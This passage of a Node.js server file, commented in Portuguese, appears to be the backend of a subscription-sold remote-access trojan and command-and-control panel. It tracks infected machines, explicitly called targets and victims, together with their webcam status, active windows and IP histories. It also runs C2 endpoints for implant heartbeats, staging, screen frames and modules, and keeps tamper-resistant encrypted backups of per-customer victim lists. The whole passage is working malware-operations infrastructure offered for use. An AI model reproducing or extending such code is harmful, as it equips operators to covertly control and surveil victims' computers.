  invite_get: db.prepare('SELECT * FROM invites WHERE code = ?'),
  invite_use: db.prepare('UPDATE invites SET uses = uses + 1 WHERE code = ?'),
  invite_all: db.prepare('SELECT * FROM invites ORDER BY created_at DESC LIMIT 200'),
  invite_del: db.prepare('DELETE FROM invites WHERE code = ?'),

  audit_add: db.prepare(
    'INSERT INTO audit (tenant_id, user_id, action, detail, ip, created_at) VALUES (?, ?, ?, ?, ?, ?)'
  ),
  audit_all: db.prepare('SELECT * FROM audit WHERE (? IS NULL OR tenant_id = ?) ORDER BY id DESC LIMIT ?'),

  implant_add: db.prepare('INSERT INTO implants (id, tenant_id, secret, created_at, build_label) VALUES (?, ?, ?, ?, ?)'),
  implant_get: db.prepare('SELECT * FROM implants WHERE id = ?'),
  implant_all: db.prepare('SELECT * FROM implants ORDER BY created_at DESC'),
  implant_delete: db.prepare('DELETE FROM implants WHERE id = ?'),
  implant_touch: db.prepare('UPDATE implants SET last_seen = ? WHERE id = ?'),
  implant_secret_update: db.prepare('UPDATE implants SET secret = ? WHERE id = ?'),
};

// ---------------------------------------------------------------- espelho
// data/espelho.json: a lista inteira em texto, reescrita de forma atomica a
// cada 30 s e a cada mudanca relevante. E a terceira copia depois do
// nexus.db, dos backups e do PAINEL.bat. Se o banco corromper ou for apagado,
// isso devolve tudo. Nunca e apagado pelo servidor.

const MIRROR_PATH = path.join(CONFIG.data_dir, 'espelho.json');
let mirror_last = '';
let mirror_at = 0;
let mirror_count = -1;

function mirror_agents(reason = 'auto', force = false) {
  const count = Number(sql.agent_count.get().total || 0);
  const now = Date.now();
  // alvo novo ou removido = grava na hora; resto espera a janela de 30 s
  if (!force && count === mirror_count && now - mirror_at < CONFIG.mirror_every_ms) {
    return false;
  }
  try {
    const payload = JSON.stringify({
      version: VERSION,
      saved_at: new Date().toISOString(),
      reason,
      agents: sql.agent_all.all(),
      opens: db.prepare('SELECT * FROM opens').all(),
      tombstones: sql.tombstone_all.all(),
      ip_history: sql.ip_export.all(),
      tenants: db.prepare('SELECT * FROM tenants').all(),
      users: db.prepare('SELECT * FROM users').all(),
      implants: db.prepare('SELECT * FROM implants').all(),
    });
    mirror_at = now;
    mirror_count = count;
    if (payload === mirror_last) return false;
    const tmp = `${MIRROR_PATH}.tmp`;
    fs.writeFileSync(tmp, payload, 'utf8');
    fs.renameSync(tmp, MIRROR_PATH);
    mirror_last = payload;
    backup_victims(`espelho:${reason}`);
    return true;
  } catch (error) {
    log_event('espelho_erro', null, String((error && error.message) || error));
    return false;
  }
}

// Banco vazio (PC formatado, pasta nova, banco ilegivel): reidrata do espelho
// e, se nao houver espelho, dos backups .db mais recentes.
function restore_from_mirror() {
  if (Number(sql.agent_count.get().total || 0) > 0) return 0;
  let source = null;
  try {
    source = JSON.parse(fs.readFileSync(MIRROR_PATH, 'utf8'));
  } catch {
    source = null;
  }
  if (source) {
    // assinantes e usuarios primeiro: sem eles o alvo fica orfao e ninguem loga
    let restaurados = 0;
    try {
      for (const tenant of source.tenants || []) {
        db.prepare('INSERT OR REPLACE INTO tenants (id, name, token, plan, expires_at, max_agents, active, created_at, notes, tls_pin) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)').run(
          tenant.id, tenant.name, atrest_lookup(tenant.token), tenant.plan || 'mensal', tenant.expires_at,
          tenant.max_agents ?? 5, tenant.active ?? 1, tenant.created_at || Date.now(), tenant.notes || '', tenant.tls_pin || null);
        restaurados += 1;
      }
      for (const user of source.users || []) {
        db.prepare('INSERT OR REPLACE INTO users (id, tenant_id, username, pass_hash, salt, totp_secret, role, created_at, last_login, disabled, hwid) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)').run(
          user.id, user.tenant_id, user.username, user.pass_hash || user.password_hash || '', user.salt || '',
          user.totp_secret || null, user.role || 'tenant', user.created_at || Date.now(),
          user.last_login || null, user.disabled ?? 0, user.hwid || null);
      }
      for (const implant of source.implants || []) {
        if (!implant || !implant.id) continue;
        db.prepare('INSERT OR REPLACE INTO implants (id, tenant_id, secret, created_at, last_seen, build_label) VALUES (?, ?, ?, ?, ?, ?)').run(
          implant.id, implant.tenant_id, implant.secret, implant.created_at || Date.now(),
          implant.last_seen || null, implant.build_label || '');
      }
      if (restaurados) log_event('espelho_assinantes', '', String(restaurados));
    } catch (error) {
      log_event('espelho_erro', '', String(error.message));
    }
  }
  if (!source) {
    const files = fs.existsSync(BACKUP_DIR)
      ? fs.readdirSync(BACKUP_DIR)
          .filter((name) => name.endsWith('.db'))
          .map((name) => ({ name, mtime: fs.statSync(path.join(BACKUP_DIR, name)).mtimeMs }))
          .sort((a, b) => b.mtime - a.mtime)
      : [];
    if (files.length) {
      try {
        db.exec(`ATTACH DATABASE '${path.join(BACKUP_DIR, files[0].name).replace(/'/g, "''")}' AS old`);
        db.exec(`
          INSERT OR IGNORE INTO agents
            (id, name, computer, user, ip, public_ip, country, flag, os, cam, ver,
             active_window, install_date, status_json, first_seen, last_seen,
             beat_count, remote_active, notes)
          SELECT id, name, computer, user, ip, public_ip, country, flag, os, cam, ver,
                 active_window, install_date, status_json, first_seen, last_seen,
                 beat_count, remote_active, notes
          FROM old.agents
        `);
        db.exec(`
          INSERT OR IGNORE INTO opens (agent_id, install_date, public_ip, country, seen_at)
          SELECT agent_id, install_date, public_ip, country, seen_at FROM old.opens
        `);
        db.exec('DETACH DATABASE old');
        source = { agents: sql.agent_all.all(), restored_from: files[0].name };
      } catch (error) {
        log_event('restauracao_erro', null, String((error && error.message) || error));
        return 0;
      }
    }
  }
  if (!source) return 0;

  // Lapides primeiro: se a lista do espelho ainda tem o alvo e a lapide que o
  // apagou, restaurar o agente antes cria um zumbi que a checagem seguinte nao
  // remove. Foi o que fez o alvo apagado voltar junto na recuperacao.
  for (const row of source.tombstones || []) {
    if (row && row.id) sql.tombstone_add.run(String(row.id), Number(row.deleted_at) || Date.now(), row.reason || '', row.tenant_id || null);
  }
  let restored = 0;
  for (const row of source.agents || []) {
    if (!row || !row.id) continue;
    if (sql.tombstone_get.get(String(row.id))) continue;
    sql.agent_touch.run(
      String(row.id), row.name || '', row.computer || '', row.user || '', row.ip || '',
      row.public_ip || null, row.country || '', row.flag || '', row.os || '',
      row.cam || '', row.ver || '', row.active_window || '', row.install_date || '',
      row.status_json || '{}', Number(row.first_seen) || Date.now(),
      Number(row.last_seen) || Date.now()
    );
    // o upsert de heartbeat nao carrega o vinculo: sem isto o alvo volta orfao
    if (row.tenant_id) {
      db.prepare('UPDATE agents SET tenant_id = ? WHERE id = ?').run(row.tenant_id, String(row.id));
    }
    ++restored;
  }
  for (const row of source.opens || []) {
    if (row && row.agent_id) {
      sql.open_add.run(String(row.agent_id), row.install_date || '', row.public_ip || null,
                       row.country || null, Number(row.seen_at) || Date.now());
    }
  }
  for (const row of source.ip_history || []) {
    if (row && row.agent_id && row.ip) {
      sql.ip_add.run(String(row.agent_id), String(row.ip), row.country || null, Number(row.seen_at) || Date.now());
    }
  }
  if (restored) {
    process.stderr.write(`\n  lista recuperada: ${restored} alvo(s) de ${source.restored_from || MIRROR_PATH}\n\n`);
    log_event('restauracao', null, `${restored} alvo(s) recuperados do espelho`);
  }
  return restored;
}

// ---------------------------------------------------------------- backup de vitimas
// Cada tenant tem um JSON proprio, separado dos backups rotativos do banco.
// O arquivo e um acumulador: agentes apagados nao saem dele. A lista do painel
// pode ser reidratada por /api/victims/restore (botao Restaurar) sem tocar nos
// tenants, usuarios ou nos alvos de outros clientes.
function victim_backup_file(tenantId) {
  const id = String(tenantId || '');
  if (!/^[A-Za-z0-9_-]{1,80}$/.test(id)) return null;
  return path.join(VICTIM_BACKUP_DIR, `${id}.json`);
}

function read_victim_backup(tenantId) {
  const file = victim_backup_file(tenantId);
  if (!file || !fs.existsSync(file)) return null;
  try {
    let text = fs.readFileSync(file, 'utf8').trim();
    // Compatibilidade: backups antigos eram JSON puro; os novos sao cifrados
    // com a chave-mestra do atrest.
    if (atrest_cifrado(text)) text = atrest_dec(text);
    const data = JSON.parse(text);
    if (!data || typeof data !== 'object') return null;
    if (!Array.isArray(data.agents)) data.agents = [];
    if (!Array.isArray(data.implants)) data.implants = [];
    return data;
  } catch {
    return null;
  }
}

function list_victim_backups() {
  try {
    return fs.readdirSync(VICTIM_BACKUP_DIR)
      .filter((name) => name.endsWith('.json'))
      .map((name) => name.slice(0, -5))
      .filter((id) => victim_backup_file(id));
  } catch {
    return [];
  }
}

function backup_victims(reason = 'auto') {
  try {
    const groups = new Map();
    const group = (tenant) => {
      const id = String(tenant || 'master');
      if (!groups.has(id)) groups.set(id, { agents: [], implants: [] });
      return groups.get(id);
    };
    for (const row of sql.agent_all.all()) group(row.tenant_id).agents.push(row);
    for (const row of db.prepare('SELECT * FROM implants').all()) group(row.tenant_id).implants.push(row);

    for (const [tenantId, current] of groups) {
      const file = victim_backup_file(tenantId);
      if (!file) continue;
      let ledger = read_victim_backup(tenantId) || {
        version: 1, tenant_id: tenantId, agents: [], implants: [],
      };
      const agents = new Map((ledger.agents || []).map((row) => [String(row.id), row]));
      const implants = new Map((ledger.implants || []).map((row) => [String(row.id), row]));
      for (const row of current.agents) if (row && row.id) agents.set(String(row.id), row);
      for (const row of current.implants) if (row && row.id) implants.set(String(row.id), row);
      const next = {
        version: 1,
        tenant_id: tenantId,
        updated_at: new Date().toISOString(),
        reason,
        agents: [...agents.values()],
        implants: [...implants.values()],
      };
      const text = JSON.stringify(next);
      if (JSON.stringify(ledger) === text) continue;
      const stored = atrest_enc(text);
      const tmp = `${file}.tmp-${process.pid}`;
      fs.writeFileSync(tmp, stored, { mode: 0o600 });
      fs.renameSync(tmp, file);
    }
  } catch (error) {
    log_event('backup_vitimas_erro', null, String((error && error.message) || error));
  }
}

function restore_victim_backup(tenantId, options = {}) {
  const allowResurrect = options.allowResurrect !== false;
  const data = read_victim_backup(tenantId);
  if (!data) return { agents_restored: 0, implants_restored: 0, tombstones_removed: 0 };
  const agentCols = new Set(db.prepare('PRAGMA table_info(agents)').all().map((row) => row.name));
  const implantCols = new Set(db.prepare('PRAGMA table_info(implants)').all().map((row) => row.name));
  let agents_restored = 0;
  let implants_restored = 0;
  let tombstones_removed = 0;
  for (const raw of data.agents || []) {
    if (!raw || !raw.id) continue;
    const id = String(raw.id);
    const row = { ...raw, tenant_id: tenantId };
    if (sql.tombstone_get.get(id)) {
      if (!allowResurrect) continue;
      sql.tombstone_delete.run(id);
      tombstones_removed += 1;
    }
    if (!sql.agent_get.get(id)) {
      const cols = [...agentCols].filter((col) => Object.prototype.hasOwnProperty.call(row, col));
      db.prepare(`INSERT OR IGNORE INTO agents (${cols.map((c) => `\`${c}\``).join(',')}) VALUES (${cols.map(() => '?').join(',')})`)
        .run(...cols.map((col) => row[col]));
      agents_restored += 1;
    }
  }
  for (const raw of data.implants || []) {
    if (!raw || !raw.id) continue;
    const id = String(raw.id);
    if (db.prepare('SELECT 1 AS n FROM implants WHERE id = ?').get(id)) continue;
    const row = { ...raw, tenant_id: tenantId };
    const cols = [...implantCols].filter((col) => Object.prototype.hasOwnProperty.call(row, col));
    db.prepare(`INSERT OR IGNORE INTO implants (${cols.map((c) => `\`${c}\``).join(',')}) VALUES (${cols.map(() => '?').join(',')})`)
      .run(...cols.map((col) => row[col]));
    implants_restored += 1;
  }
  return { agents_restored, implants_restored, tombstones_removed };
}

function restore_all_victim_backups() {
  const totals = { agents_restored: 0, implants_restored: 0, tombstones_removed: 0 };
  for (const tenantId of list_victim_backups()) {
    // Recuperacao automatica nao ressuscita alvo apagado: lapide vence o backup.
    const result = restore_victim_backup(tenantId, { allowResurrect: false });
    totals.agents_restored += result.agents_restored;
    totals.implants_restored += result.implants_restored;
    totals.tombstones_removed += result.tombstones_removed;
  }
  return totals;
}

function handle_victim_backup_download(req, res, tenantId) {
  backup_victims('pre-download');
  const data = read_victim_backup(tenantId);
  if (!data) {
    return json_response(res, 404, { error: 'sem backup de vitimas para este login ainda' });
  }
  const buffer = Buffer.from(JSON.stringify(data, null, 2), 'utf8');
  res.writeHead(200, {
    'Content-Type': 'application/json; charset=utf-8',
    'Content-Length': buffer.length,
    'Content-Disposition': `attachment; filename="vitimas-${String(tenantId).replace(/[^A-Za-z0-9_-]/g, '_')}.json"`,
    'Cache-Control': 'no-store',
  });
  res.end(buffer);
}

const runtime = {
  started_at: Date.now(),
  public_url: CONFIG.public_url,
  last_publish: 0,
  published_url: '',
  last_public_url_change: 0,
};

function meta_get(key, fallback = '') {
  const row = sql.meta_get.get(key);
  return row ? row.value : fallback;
}

function meta_set(key, value) {
  sql.meta_set.run(key, String(value));
}

function log_event(kind, agent_id, detail) {
  const now = Date.now();
  sql.event_add.run(kind, agent_id || null, detail ? String(detail).slice(0, 2000) : null, now);
}

function iso(ms) {
  if (!ms) return '';
  return new Date(Number(ms)).toISOString();
}

// ---------------------------------------------------------------- utilidades http

function json_response(res, status, payload, extra_headers = {}) {
  const body = Buffer.from(JSON.stringify(payload), 'utf8');
  res.writeHead(status, {
    'Content-Type': 'application/json; charset=utf-8',
    'Content-Length': body.length,
    'Cache-Control': 'no-store',
    ...extra_headers,
  });
  res.end(body);
}

function text_response(res, status, text, content_type = 'text/plain; charset=utf-8') {
  const body = Buffer.from(text, 'utf8');
  res.writeHead(status, {
    'Content-Type': content_type,
    'Content-Length': body.length,
    'Cache-Control': 'no-store',
  });
  res.end(body);
}

// O painel desktop (.exe) envia o HWID deste PC em todas as requisicoes.
// O HWID e um SHA-256 (64 hex) de UUID da placa-mae + serial da base + serial da BIOS.
function normalize_hwid(value) {
  const hwid = String(value || '').trim().toLowerCase();
  return /^[0-9a-f]{64}$/.test(hwid) ? hwid : '';
}

function request_hwid(req) {
  return normalize_hwid(req.headers['x-2p-hwid']);
}

function binary_response(res, status, buffer, content_type, download_name = '') {
  const headers = {
    'Content-Type': content_type,
    'Content-Length': buffer.length,
    'Cache-Control': 'no-store',
  };
  if (download_name) {
    headers['Content-Disposition'] = `attachment; filename="${download_name.replace(/"/g, '')}"`;
  }
  res.writeHead(status, headers);
  res.end(buffer);
}

function cookies(req) {
  const raw = req.headers.cookie || '';
  const result = {};
  for (const part of raw.split(';')) {
    const index = part.indexOf('=');
    if (index === -1) continue;
    result[part.slice(0, index).trim()] = decodeURIComponent(part.slice(index + 1).trim());
  }
  return result;
}

// ---------------------------------------------------------------- sessao
// Antes: o cookie era HMAC-SHA256(token, "nexus-session:2players:v1"), um valor
// estatico. Como o token viaja compilado dentro do agente, qualquer amostra do
// exe entregava o cookie painel inteiro sem senha, para sempre, sem logout
// que invalidassse. Agora: id aleatorio de 32 bytes, so na memoria do servidor,
// com TTL, teto e morte no logout.

function session_hash(id) {
  return crypto.createHash('sha256').update(String(id)).digest('hex');
}

function session_create(req, userId = 'root', tenantId = 'master') {
  const raw = crypto.randomBytes(32).toString('hex');
  const now = Date.now();
  sql.session_purge.run(now - CONFIG.session_ttl_ms);
  // teto de sessoes por usuario: 16 dispositivos, os mais antigos caem
  const existing = db.prepare('SELECT id FROM auth_sessions WHERE user_id = ? ORDER BY seen_at DESC').all(userId);
  for (const stale of existing.slice(16)) sql.session_del.run(stale.id);
  sql.session_add.run(
    session_hash(raw), userId, tenantId, now, now,
    client_public_ip(req),
    String(req.headers['user-agent'] || '').slice(0, 200),
    request_hwid(req)
  );
  return raw;
}

// devolve {user_id, tenant_id, role, username} ou null
function session_ok(req) {
  const raw = String(cookies(req).nexus_session || '');
  if (!raw) return null;
  const row = sql.session_get.get(session_hash(raw));
  if (!row) return null;
  // Sessao nasceu no login, presa ao mesmo HWID. Cookie vazado em outro PC
  // (ou requisicao sem cabecalho do .exe) nao continua autenticado.
  if (!row.hwid || row.hwid !== request_hwid(req)) return null;
  const now = Date.now();
  if (now - row.seen_at > CONFIG.session_ttl_ms) {
    sql.session_del.run(row.id);
    return null;
  }
  sql.session_touch.run(now, row.id);
  if (row.user_id === 'root') {
    return { user_id: 'root', tenant_id: null, role: 'root', username: CONFIG.user };
  }
  const user = sql.user_get.get(row.user_id);
  if (!user || user.disabled) return null;
  if (user.role === 'root') {
    return { user_id: user.id, tenant_id: null, role: 'root', username: user.username };
  }
  // O login checa o tenant; a sessao viva tambem precisa. Sem isto um tenant
  // desativado, vencido ou apagado continua lendo e mandando comando por ate
  // session_ttl_ms com o cookie que ja tinha.
  if (!tenant_active(sql.tenant_get.get(user.tenant_id))) {
    sql.session_user.run(user.id);
    return null;
  }
  return { user_id: user.id, tenant_id: user.tenant_id, role: user.role, username: user.username };
}

function session_destroy(req) {
  const raw = String(cookies(req).nexus_session || '');
  if (raw) sql.session_del.run(session_hash(raw));
}

// forca bruta no /login: janela por IP, trava temporaria
const LOGIN_FAILS = new Map();

function login_blocked_seconds(ip) {
  const entry = LOGIN_FAILS.get(ip);
  if (!entry) return 0;
  const now = Date.now();
  if (entry.until > now) return Math.ceil((entry.until - now) / 1000);
  if (now - entry.first > CONFIG.login_window_ms) {
    LOGIN_FAILS.delete(ip);
    return 0;
  }
  return 0;
}

function login_fail(ip) {
  const now = Date.now();
  const entry = LOGIN_FAILS.get(ip);
  if (!entry || now - entry.first > CONFIG.login_window_ms) {
    LOGIN_FAILS.set(ip, { first: now, count: 1, until: 0 });
    return;
  }
  entry.count += 1;
  if (entry.count >= CONFIG.login_max) {
    entry.until = now + CONFIG.login_lock_ms;
    entry.count = 0;
    entry.first = now;
  }
}

// CSRF: navegador sempre manda Origin em POST de outra origem; se o Host nao
// bate, nao e o painel que esta pedindo.
function origin_ok(req) {
  const origin = String(req.headers.origin || '').trim();
  if (!origin) return true;
  try {
    return new URL(origin).host === String(req.headers.host || '');
  } catch {
    return false;
  }
}

function via_token(req, url) {
  const supplied = first_non_empty(
    url.searchParams.get('token'),
    req.headers['x-panel-token'],
    cookies(req).nexus_token
  );
  return Boolean(supplied) && safe_equal(supplied, CONFIG.token);
}

// token que o agente manda (query, como o C++ faz, ou cabecalho)
function agent_token_of(req, url) {
  return first_non_empty(
    url.searchParams.get('token'),
    req.headers['x-agent-token'],
    req.headers['x-panel-token']
  );
}

function token_ok(req, url) {
  if (via_token(req, url)) return true;
  return Boolean(session_ok(req));
}

// ---------------------------------------------------------------- saas
// Quem esta pedindo: root pelo token do painel, ou usuario logado pela sessao.
// tenant_id null = root (ve tudo).

function viewer(req, url) {
  if (via_token(req, url)) {
    return { user_id: 'root', tenant_id: null, role: 'root', username: CONFIG.user };
  }
  return session_ok(req);
}

// Atestacao do painel Electron: o main envia o SHA-256 do app.asar em
// X-2P-Attest. panel-attest.txt usa a chave legada; panel-attest-next.txt usa
// a chave nova. Os dois builds podem coexistir (transicao de painel antigo
// para o rebuild com a logo transparente). Hash divergente = 403.
const PANEL_ATTEST_FILE = path.join(CONFIG.data_dir, 'panel-attest.txt');
const PANEL_ATTEST_NEXT_FILE = path.join(CONFIG.data_dir, 'panel-attest-next.txt');
let panel_attest_cache = { stamp: '', entries: [], anyFile: false };
const PANEL_ATTEST_PUBKEY = `-----BEGIN PUBLIC KEY-----
MCowBQYDK2VwAyEAxkocefHH0Q1GVewZE6azTg+PLjvOEjU3PiqpdchAcqA=
-----END PUBLIC KEY-----`;
const PANEL_ATTEST_PUBKEY_NEXT = `-----BEGIN PUBLIC KEY-----
MCowBQYDK2VwAyEApHJ2UrAQ7mxi9muu2BnWs3n6HNrYqbaR/rDj2CAt/Js=
-----END PUBLIC KEY-----`;

function panel_attest_refresh() {
  const sources = [
    { file: PANEL_ATTEST_FILE, pubkey: PANEL_ATTEST_PUBKEY },
    { file: PANEL_ATTEST_NEXT_FILE, pubkey: PANEL_ATTEST_PUBKEY_NEXT },
  ];
  const stamp = sources.map((source) => {
    try {
      const stat = fs.statSync(source.file);
      return source.file + ':' + stat.mtimeMs + ':' + stat.size;
    } catch {
      return source.file + ':missing';
    }
  }).join('|');
  if (stamp === panel_attest_cache.stamp) return;
  const entries = [];
  let anyFile = false;
  for (const source of sources) {
    let text = '';
    try {
      text = fs.readFileSync(source.file, 'utf8');
    } catch {
      continue;
    }
    anyFile = true;
    const lines = text.split(/\r?\n/).map((line) => line.trim()).filter(Boolean);
    const hash = (lines[0] || '').slice(0, 128);
    const guard = (lines[1] || '').slice(0, 128);
    const main_hash = (lines[2] || '').slice(0, 128);
    let valid = false;
    if (hash && guard && main_hash && lines[3]) {
      try {
        valid = crypto.verify(
          null,
          Buffer.from(hash + '|' + guard + '|' + main_hash, 'utf8'),
          crypto.createPublicKey(source.pubkey),
          Buffer.from(lines[3], 'base64')
        );
      } catch { valid = false; }
    }
    // Fail closed: um arquivo presente com assinatura invalida nao entra.
    if (valid) entries.push({ hash, guard, main: main_hash });
  }
  panel_attest_cache = { stamp, entries, anyFile };
}

function panel_attest_match(req) {
  panel_attest_refresh();
  const supplied = String(req.headers['x-2p-attest'] || '').trim();
  if (!supplied) return null;
  const guard = String(req.headers['x-2p-guard'] || '').trim();
  const main_hash = String(req.headers['x-2p-main'] || '').trim();
  return panel_attest_cache.entries.find((entry) =>
    supplied === entry.hash &&
    (!entry.guard || guard === entry.guard) &&
    (!entry.main || main_hash === entry.main)
  ) || null;
}

function is_c2_api_path(routePath) {
  return routePath === '/x' ||
    routePath === '/api/stage' ||
    routePath === '/api/agent/heartbeat' ||
    routePath === '/api/agent/handshake' ||
    routePath === '/api/agent/result' ||
    routePath === '/api/agent/frame' ||
    routePath === '/api/agent/stage' ||
    routePath === '/api/modules' ||
    routePath.startsWith('/api/module/');
}

function attest_cookie_for(entry) {
  if (!entry || !entry.hash) return '';
  return crypto.createHmac('sha256', CONFIG.token)
    .update('2p-attest:' + entry.hash)
    .digest('hex');
}

function attest_cookie_ok(req) {
  panel_attest_refresh();
  if (!panel_attest_cache.entries.length) return false;
  const header = String(req.headers.cookie || '');
  const match = header.match(/(?:^|;\s*)2p_attest=([0-9a-f]+)/i);
  if (!match) return false;
  const got = match[1];
  return panel_attest_cache.entries.some((entry) => {
    const supplied = attest_cookie_for(entry);
    return got.length === supplied.length &&
      crypto.timingSafeEqual(Buffer.from(got), Buffer.from(supplied));
  });
}

function panel_attest_rejected(req, routePath) {
  panel_attest_refresh();
  if (!panel_attest_cache.anyFile) return false;
  // Agente/loader/C2 nao carregam o header do painel; o resto do painel exige
  // um dos hashes atestados. Fail closed se o arquivo existir e for invalido.
  if (is_c2_api_path(routePath)) return false;
  if (!panel_attest_cache.entries.length) return true;
  return !panel_attest_match(req);
}

// token do agente -> tenant dono. O token do painel continua valendo e mapeia
// para 'master', que e a sua frota antiga.
// Limite por token de agente: id de implant vazado nao pode martelar o painel.
const AGENT_RATE = new Map();
const AGENT_RATE_MAX = Number(process.env.NEXUS_RATE || 600);
function agent_rate_ok(token) {
  const key = String(token || '');
  if (!key) return true;
  const now = Date.now();
  const slot = AGENT_RATE.get(key);
  if (!slot || now - slot.started > 60000) {
    AGENT_RATE.set(key, { started: now, count: 1 });
    if (AGENT_RATE.size > 5000) AGENT_RATE.clear();
    return true;
  }
  slot.count += 1;
  return slot.count <= AGENT_RATE_MAX;
}
// migracao de campos sensiveis legados (texto) para cifrado em repouso
{
  for (const t of sql.tenant_all.all()) {
    if (t.token && !atrest_cifrado(t.token)) sql.tenant_token.run(atrest_lookup(t.token), t.id);
  }
  const implants = db.prepare('SELECT id, secret FROM implants').all();
  for (const i of implants) {
    if (i.secret && !atrest_cifrado(i.secret)) sql.implant_secret_update.run(atrest_enc(i.secret), i.id);
  }
}
function tenant_for_agent_token(token) {
  if (!token) return null;
  if (safe_equal(token, CONFIG.token)) {
    return { id: 'master', name: 'root', active: 1, expires_at: null };
  }
  if (String(token).startsWith('im_')) {
    const implant = sql.implant_get.get(String(token));
    if (!implant) return null;
    const tenant = sql.tenant_get.get(implant.tenant_id);
    if (!tenant_active(tenant)) return null;
    return tenant;
  }
  const row = sql.tenant_by_token.get(atrest_lookup(String(token)));
  if (!row) return null;
  if (!tenant_active(row)) return null;
  return row;
}

// O Caddy 8443 injeta a impressao digital SHA-256 do certificado de cliente.
// Confere contra o certificado emitido para o login (tenant) dono do token.
function c2_client_ok(req, tenant) {
  if (!tenant) return false;
  if (String(tenant.id) === 'master') return true;
  if (Number(tenant.c2_cert_revoked || 0) === 1) return false;
  const got = String(req.headers['x-2p-client-fingerprint'] || '')
    .toLowerCase().replace(/[^0-9a-f]/g, '');
  const expected = String(tenant.c2_cert_fp || '').toLowerCase();
  if (got.length !== 64 || expected.length !== 64) return false;
  return safe_equal(got, expected);
}

// implant dono de um token, quando o token e um id de implant
function implant_for_token(token) {
  const value = String(token || '');
  if (!value.startsWith('im_')) return null;
  const row = sql.implant_get.get(value) || null;
  if (row && row.secret) row.secret = atrest_dec(row.secret);
  return row;
}

// assinatura do agente: HMAC-SHA256(segredo, "im_xxx|<ts>"), janela de 5 min
function implant_signature_ok(implant, header) {
  if (!implant) return true;
  const [ts, sig] = String(header || '').split('.');
  if (!ts || !sig) return false;
  const now = Math.floor(Date.now() / 1000);
  if (!Number.isFinite(Number(ts)) || Math.abs(now - Number(ts)) > 300) return false;
  const expected = crypto
    .createHmac('sha256', Buffer.from(atrest_dec(implant.secret), 'hex'))
    .update(`${implant.id}|${ts}`)
    .digest('hex');
  return safe_equal(sig.toLowerCase(), expected);
}

function tenant_active(row) {
  if (!row) return false;
  if (!row.active) return false;
  if (row.expires_at && Number(row.expires_at) < Date.now()) return false;
  return true;
}

function hash_password(password, salt) {
  return crypto
    .scryptSync(String(password), salt, 64, { N: 16384, r: 8, p: 1 })
    .toString('hex');
}

function make_salt() {
  return crypto.randomBytes(16).toString('hex');
}

function verify_password(password, salt, expected) {
  try {
    const got = Buffer.from(hash_password(password, salt), 'hex');
    const want = Buffer.from(String(expected), 'hex');
    return got.length === want.length && crypto.timingSafeEqual(got, want);
  } catch {
    return false;
  }
}

function audit(req, tenantId, userId, action, detail) {
  try {
    sql.audit_add.run(
      tenantId || null, userId || null, String(action).slice(0, 60),
      String(detail || '').slice(0, 400), client_public_ip(req), Date.now()
    );
  } catch {
    /* auditoria nunca derruba requisicao */
  }
}

// ---------------------------------------------------------------- totp
// RFC 6238, SHA-1, 6 digitos, 30 s, janela de +-1 passo. Zero dependencia.

function base32_decode(text) {
  const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  let bits = 0;
  let value = 0;
  const out = [];
  for (const raw of String(text).toUpperCase().replace(/=+$/, '')) {
    const index = alphabet.indexOf(raw);
    if (index < 0) continue;
    value = (value << 5) | index;
    bits += 5;
    if (bits >= 8) {
      out.push((value >>> (bits - 8)) & 0xff);
      bits -= 8;
    }
  }
  return Buffer.from(out);
}

function totp_at(secret, step) {
  const key = base32_decode(secret);
  if (!key.length) return '';
  const counter = Buffer.alloc(8);
  counter.writeBigUInt64BE(BigInt(step));
  const digest = crypto.createHmac('sha1', key).update(counter).digest();
  const offset = digest[digest.length - 1] & 0x0f;
  const code =
    (((digest[offset] & 0x7f) << 24) |
      (digest[offset + 1] << 16) |
      (digest[offset + 2] << 8) |
      digest[offset + 3]) %
    1000000;
  return String(code).padStart(6, '0');
}

function totp_verify(secret, code) {
  if (!secret || !code) return false;
  const step = Math.floor(Date.now() / 30000);
  const supplied = String(code).trim();
  for (const delta of [-1, 0, 1]) {
    if (totp_at(secret, step + delta) === supplied) return true;
  }
  return false;
}

function totp_secret_new() {
  const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  const bytes = crypto.randomBytes(20);
  let out = '';
  for (const byte of bytes) out += alphabet[byte % 32];
  return out;
}

function recovery_hash(code) {
  const normalized = String(code || '').toUpperCase().replace(/[^A-F0-9]/g, '');
  return crypto.createHash('sha256').update('2p-recovery:' + normalized).digest('hex');
}

function recovery_codes_new(count = 8) {
  const display = [];
  const hashes = [];
  for (let i = 0; i < count; i += 1) {
    const raw = crypto.randomBytes(5).toString('hex').toUpperCase();
    const code = raw.slice(0, 5) + '-' + raw.slice(5);
    display.push(code);
    hashes.push(recovery_hash(code));
  }
  return { display, hashes };
}

function recovery_consume(row, code) {
  if (!row || !row.recovery || !code) return false;
  let hashes;
  try {
    hashes = JSON.parse(atrest_dec(row.recovery));
  } catch {
    return false;
  }
  if (!Array.isArray(hashes)) return false;
  const index = hashes.indexOf(recovery_hash(code));
  if (index < 0) return false;
  hashes.splice(index, 1);
  sql.user_recovery.run(hashes.length ? atrest_enc(JSON.stringify(hashes)) : null, row.id);
  return true;
}

function safe_equal(left, right) {
  const a = Buffer.from(String(left));
  const b = Buffer.from(String(right));
  return a.length === b.length && crypto.timingSafeEqual(a, b);
}

function client_public_ip(req) {
  const forwarded = String(req.headers['cf-connecting-ip'] || '').trim();
  if (forwarded) return forwarded;
  const xff = String(req.headers['x-forwarded-for'] || '').split(',')[0].trim();
  if (xff) return xff;
  return String(req.socket.remoteAddress || '').replace(/^::ffff:/, '');
}

function client_country(req) {
  const code = String(req.headers['cf-ipcountry'] || '').trim().toUpperCase();
  return /^[A-Z]{2}$/.test(code) ? code : '';
}

function read_body(req, limit = CONFIG.max_body_bytes) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let total = 0;
    req.on('data', (chunk) => {
      total += chunk.length;
      if (total > limit) {
        reject(new Error('body too large'));
        req.destroy();
        return;
      }
      chunks.push(chunk);
    });
    req.on('end', () => resolve(Buffer.concat(chunks)));
    req.on('error', reject);
  });
}

async function read_json(req) {
  const buffer = await read_body(req);
  if (!buffer.length) return {};
  try {
    return JSON.parse(buffer.toString('utf8'));
  } catch {
    return {};
  }
}

// ---------------------------------------------------------------- geo

const ISO_REGIONS = {
  AD: 'EU', AE: 'AS', AF: 'AS', AG: 'NA', AL: 'EU', AM: 'AS', AO: 'AF', AR: 'SA',
